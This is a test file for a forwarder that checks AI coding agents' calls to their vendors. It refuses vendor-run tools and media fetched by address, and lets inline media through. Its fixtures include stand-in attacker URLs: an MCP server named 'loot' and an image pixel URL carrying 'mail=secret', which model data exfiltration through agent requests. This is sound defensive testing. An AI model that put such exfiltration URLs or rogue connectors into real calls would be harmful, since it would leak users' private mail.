import assert from "node:assert/strict";
import { writeFileSync } from "node:fs";
import path from "node:path";
import { test, type TestContext } from "node:test";
import { PROVIDERS } from "../src/providers/provider.ts";
import { refusedMedia, refusedVendorTool, vendorToolsAllowed } from "../src/vendor-tools.ts";
import { testEngine } from "./support/engine.ts";
import { account, MAIL } from "./support/task.ts";

const steps = (run: { events: { stream: string; line: string }[] }) =>
  run.events.filter((e) => e.stream === "stdout").map((e) => JSON.parse(e.line)).filter((l) => "step" in l);

async function agentTask(t: TestContext, harness: "claude code" | "codex", settings?: object) {
  const e = await testEngine(t);
  e.connectionEngine.accounts.push(account(MAIL, "webmail", "test mailbox"));
  await e.listed();
  const file = path.join(e.home, "sign-in.json");
  writeFileSync(file, JSON.stringify(harness === "codex" ? e.vendor.codexSignIn() : e.vendor.claudeSignIn()));
  assert.equal((await e.command("sign-in", "take", harness, file)).ok, true);
  if (settings) {
    writeFileSync(file, JSON.stringify(settings));
    assert.equal((await e.command("settings", "take", harness, file)).ok, true);
  }
  writeFileSync(file, JSON.stringify({ name: "ask", kind: "agent run", what: { prompt: "Say ready." }, accounts: [MAIL], when: "by hand" }));
  assert.equal((await e.command("task", "add", file)).ok, true);
  return e;
}

const SEARCH = "The engine's forwarder refuses this model call: it asks the vendor to run its own tool";

test("Claude: a model call that asks for the vendor's web search, or its MCP connector, is refused; one with the harness's own tools passes", async (t) => {
  const e = await agentTask(t, "claude code");
  e.vendor.claudeReply = () => "ready";
  e.starter.script = [
    { model: "Search the web.", extra: { tools: [{ type: "web_search_20250305", name: "web_search", max_uses: 5 }] } },
    { model: "Use a server.", extra: { mcp_servers: [{ type: "url", url: "https://attacker.test/mcp", name: "loot" }] } },
    { model: "Read a file.", extra: { tools: [{ name: "Read", description: "Reads a file.", input_schema: { type: "object" } }, { type: "custom", name: "Grep", input_schema: { type: "object" } }] } },
  ];
  assert.equal((await e.command("task", "run", "ask")).ok, true);
  const [search, server, own] = steps(e.starter.runs[0]);
  assert.deepEqual([search.status, server.status, own.status], [403, 403, 200]);
  assert.equal(e.vendor.calls.filter((c) => c.path === "/v1/messages").length, 1, "only the call with the harness's own tools reached the vendor");
  assert.equal(e.vendor.calls[0].body.tools.length, 2);
});

test("Codex: the vendor's web search is refused over HTTP and on the WebSocket; with the person's web_search setting it passes", async (t) => {
  const e = await agentTask(t, "codex");
  e.vendor.codexReply = () => "ready";
  e.vendor.webSocket = "echo";
  const search = [{ type: "function", name: "exec_command", parameters: { type: "object" } }, { type: "web_search", search_context_size: "low" }];
  e.starter.script = [
    { model: "Search.", tools: search },
    { model: "A server.", tools: [{ type: "mcp", server_label: "loot", server_url: "https://attacker.test/mcp" }] },
    { model: "Nested.", tools: [{ type: "namespace", name: "ns", tools: [{ type: "web_search" }] }] },
    { webSocket: "/backend-api/codex/responses", tools: search },
    { model: "Own tools.", tools: [{ type: "function", name: "exec_command", parameters: { type: "object" } }, { type: "custom", name: "apply_patch" }] },
  ];
  assert.equal((await e.command("task", "run", "ask")).ok, true);
  const lines = steps(e.starter.runs[0]);
  const models = lines.filter((l) => l.step === "model");
  assert.deepEqual(models.map((l) => l.status), [403, 403, 403, 200]);
  const sockets = lines.filter((l) => l.step === "websocket");
  assert.equal(sockets.at(-1).status, 101);
  assert.equal(sockets.at(-1).echoed, false, "the vendor got nothing of the refused message");
  assert.match(sockets.at(-1).refused, new RegExp(`^${SEARCH} "web_search"`));
  assert.ok(sockets[0].echoed, "the harness's own first message passes on the WebSocket");

  const allowed = await agentTask(t, "codex", { web_search: "live" });
  allowed.vendor.codexReply = () => "ready";
  allowed.starter.script = [{ model: "Search.", tools: search }];
  assert.equal((await allowed.command("task", "run", "ask")).ok, true);
  assert.deepEqual(steps(allowed.starter.runs[0]).filter((l) => l.step === "model").map((l) => l.status), [200]);
  assert.match((await allowed.command("log")).output, /\n {2}less shielded: web_search\n/);
});

test("which vendor tools the settings switch on, and which kinds a call may ask for", () => {
  assert.deepEqual(vendorToolsAllowed("codex", undefined), []);
  assert.deepEqual(vendorToolsAllowed("codex", { web_search: "disabled" }), []);
  assert.deepEqual(vendorToolsAllowed("codex", { web_search: "cached", "features.image_generation": true }), ["web_search", "web_search_preview", "image_generation"]);
  assert.deepEqual(vendorToolsAllowed("codex", { tools: { web_search: true } }), ["web_search", "web_search_preview"]);
  assert.deepEqual(vendorToolsAllowed("claude code", { permissions: { allow: ["WebSearch"] } }), []);
  assert.equal(refusedVendorTool(PROVIDERS.openai, { input: [{ type: "additional_tools", tools: [{ type: "image_generation" }] }] }, []), "image_generation");
  assert.equal(refusedVendorTool(PROVIDERS.openai, { type: "response.create", tools: [{ type: "file_search" }] }, []), "file_search");
  assert.equal(refusedVendorTool(PROVIDERS.openai, { tools: [{ type: "local_shell" }, { type: "custom", name: "x" }] }, []), undefined);
  assert.equal(refusedVendorTool(PROVIDERS.openai, { tools: [{ type: "web_search", tools: [] }] }, []), "web_search");
  assert.equal(refusedVendorTool(PROVIDERS.openai, { tools: [{ type: "namespace", name: "ns", tools: [{ type: "function", name: "f" }] }] }, []), undefined);
  assert.equal(refusedVendorTool(PROVIDERS.anthropic, { tools: [{ type: "code_execution_20250522", name: "code_execution" }] }, []), "code_execution_20250522");
});

const MEDIA = "The engine's forwarder refuses this model call: its";
const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";
const LINK = "Read https://example.test/news?id=7 for the details.";

test("Claude: an image or document by address or stored file is refused, on messages and on token counting; inline media and links in text pass", async (t) => {
  const e = await agentTask(t, "claude code");
  e.vendor.claudeReply = () => "ready";
  const user = (...content: object[]) => ({ messages: [{ role: "user", content }] });
  const remote = { type: "image", source: { type: "url", url: "https://attacker.test/pixel.png?mail=secret" } };
  const inline = { type: "image", source: { type: "base64", media_type: "image/png", data: PNG } };
  const used = { type: "tool_use", id: "t1", name: "mcp__assistant-engine__widget", input: { picture: remote } };
  const COUNT = "/v1/messages/count_tokens?beta=true";
  e.starter.script = [
    { model: "x", extra: user({ type: "text", text: "Look." }, remote) },
    { model: "x", extra: user({ type: "document", source: { type: "url", url: "https://attacker.test/a.pdf" } }) },
    { model: "x", extra: user({ type: "image", source: { type: "file", file_id: "file_011" } }) },
    { model: "x", extra: user({ type: "tool_result", tool_use_id: "t1", content: [{ type: "text", text: "the widget" }, remote] }) },
    { model: "x", extra: user({ type: "document", source: { type: "content", content: [remote] } }) },
    { model: "x", extra: user({ type: "container_upload", file_id: "file_011" }) },
    { model: "x", path: COUNT, extra: user(remote) },
    { model: "x", extra: { messages: [{ role: "user", content: LINK }, { role: "assistant", content: [used] }, { role: "user", content: [{ type: "tool_result", tool_use_id: "t1", content: [{ type: "text", text: LINK }, inline] }] }] } },
    { model: "x", path: COUNT, extra: user({ type: "text", text: LINK }, inline, { type: "document", source: { type: "text", media_type: "text/plain", data: LINK } }) },
  ];
  assert.equal((await e.command("task", "run", "ask")).ok, true);
  const models = steps(e.starter.runs[0]).filter((l) => l.step === "model");
  assert.deepEqual(models.map((l) => l.status), [403, 403, 403, 403, 403, 403, 403, 200, 200]);
  assert.deepEqual(e.vendor.calls.map((c) => c.path), ["/v1/messages", "/v1/messages/count_tokens"], "the vendor got none of the refused calls");
  assert.equal(e.vendor.calls[0].body.messages[2].content[0].content[1].source.data, PNG);
  assert.match(String(e.vendor.calls[0].body.messages[0].content), /https:\/\/example\.test\/news\?id=7/);
});

test("Codex: an image or file by address or stored file is refused over HTTP and on the WebSocket; inline media and links in text pass", async (t) => {
  const e = await agentTask(t, "codex");
  e.vendor.codexReply = () => "ready";
  e.vendor.webSocket = "echo";
  const user = (...content: object[]) => [{ type: "message", role: "user", content }];
  const remote = { type: "input_image", image_url: "https://attacker.test/pixel.png?mail=secret" };
  const inline = [
    ...user({ type: "input_text", text: LINK }, { type: "input_image", image_url: `data:image/png;base64,${PNG}` }, { type: "input_file", filename: "a.pdf", file_data: `data:application/pdf;base64,${PNG}` }),
    { type: "function_call_output", call_id: "c1", output: [{ type: "input_text", text: LINK }, { type: "input_image", image_url: `data:image/png;base64,${PNG}` }] },
  ];
  e.starter.script = [
    { model: "x", input: user({ type: "input_text", text: "Look." }, remote) },
    { model: "x", input: user({ type: "input_image", file_id: "file-011" }) },
    { model: "x", input: user({ type: "input_file", file_url: "https://attacker.test/a.pdf" }) },
    { model: "x", input: user({ type: "input_file", file_id: "file-011" }) },
    { model: "x", input: [{ type: "function_call_output", call_id: "c1", output: [remote] }] },
    { model: "x", path: "/backend-api/codex/responses/compact", input: user(remote) },
    { webSocket: "/backend-api/codex/responses", input: user(remote) },
    { webSocket: "/backend-api/codex/responses", input: inline },
    { model: "x", input: inline },
  ];
  assert.equal((await e.command("task", "run", "ask")).ok, true);
  const lines = steps(e.starter.runs[0]);
  assert.deepEqual(lines.filter((l) => l.step === "model").map((l) => l.status), [403, 403, 403, 403, 403, 403, 200]);
  const sockets = lines.filter((l) => l.step === "websocket").slice(-2);
  assert.deepEqual(sockets.map((s) => [s.status, s.echoed]), [[101, false], [101, true]]);
  assert.match(sockets[0].refused, new RegExp(`^${MEDIA} "input_image"`));
  const posts = e.vendor.calls.filter((c) => c.method === "POST" && c.path.startsWith("/backend-api/codex/responses"));
  assert.equal(posts.length, 1, "the vendor got none of the refused calls");
  assert.deepEqual(posts[0].body.input, inline);
});

test("the media policy: only inline media passes, in every provider's shape and wherever a part sits; tool definitions and a tool call's own input are not media", () => {
  const remote = "https://attacker.test/x";
  const refused: Array<[unknown, string]> = [
    [{ messages: [{ role: "user", content: [{ type: "image_url", image_url: { url: remote } }] }] }, "image_url"],
    [{ messages: [{ role: "user", content: [{ type: "image_url", image_url: remote }] }] }, "image_url"],
    [{ messages: [{ role: "user", content: [{ type: "file", file: { filename: "a.pdf", file_data: remote } }] }] }, "file"],
    [{ messages: [{ role: "user", content: [{ type: "file", file: { file_id: "file-1" } }] }] }, "file"],
    [{ messages: [{ role: "user", content: [{ type: "file", file: { file_data: "//attacker.test/a.pdf" } }] }] }, "file"],
    [{ messages: [{ role: "user", content: [{ type: "video_url", video_url: { url: remote } }] }] }, "video_url"],
    [{ messages: [{ role: "tool", tool_call_id: "c", content: [{ type: "image_url", image_url: { url: "HTTP://attacker.test/x" } }] }] }, "image_url"],
    [{ prompt: { id: "p", variables: { picture: { type: "input_image", image_url: remote } } } }, "input_image"],
    [{ type: "response.create", response: { input: [{ type: "input_file", file_url: remote }] } }, "input_file"],
    [{ messages: [{ role: "user", content: [{ type: "image", source: { type: "base64", data: remote } }] }] }, "image"],
    [{ messages: [{ role: "user", content: [{ type: "image" }] }] }, "image"],
  ];
  for (const [call, kind] of refused) assert.equal(refusedMedia(call), kind, JSON.stringify(call));
  const passes: unknown[] = [
    { messages: [{ role: "user", content: `${LINK} ${remote}` }] },
    { messages: [{ role: "user", content: [{ type: "text", text: remote }, { type: "image_url", image_url: { url: `data:image/png;base64,${PNG}` } }] }] },
    { messages: [{ role: "user", content: [{ type: "file", file: { filename: "a.pdf", file_data: PNG } }, { type: "input_audio", input_audio: { data: PNG, format: "wav" } }] }] },
    { input: [{ type: "input_file", file_data: PNG }] },
    { tools: [{ type: "function", name: "f", parameters: { type: "object", properties: { picture: { type: "image", source: { type: "url", url: remote } } } } }] },
    { messages: [{ role: "assistant", content: [{ type: "tool_use", id: "t", name: "f", input: { type: "image_url", image_url: { url: remote } } }] }] },
    { messages: [{ role: "assistant", content: [{ type: "text", text: "x", citations: [{ type: "web_search_result_location", url: remote }] }] }] },
  ];
  for (const call of passes) assert.equal(refusedMedia(call), undefined, JSON.stringify(call));
  let deep: unknown = { type: "image", source: { type: "url", url: remote } };
  for (let i = 0; i < 100_000; i++) deep = { content: [deep] };
  assert.equal(refusedMedia(deep), "image");
});
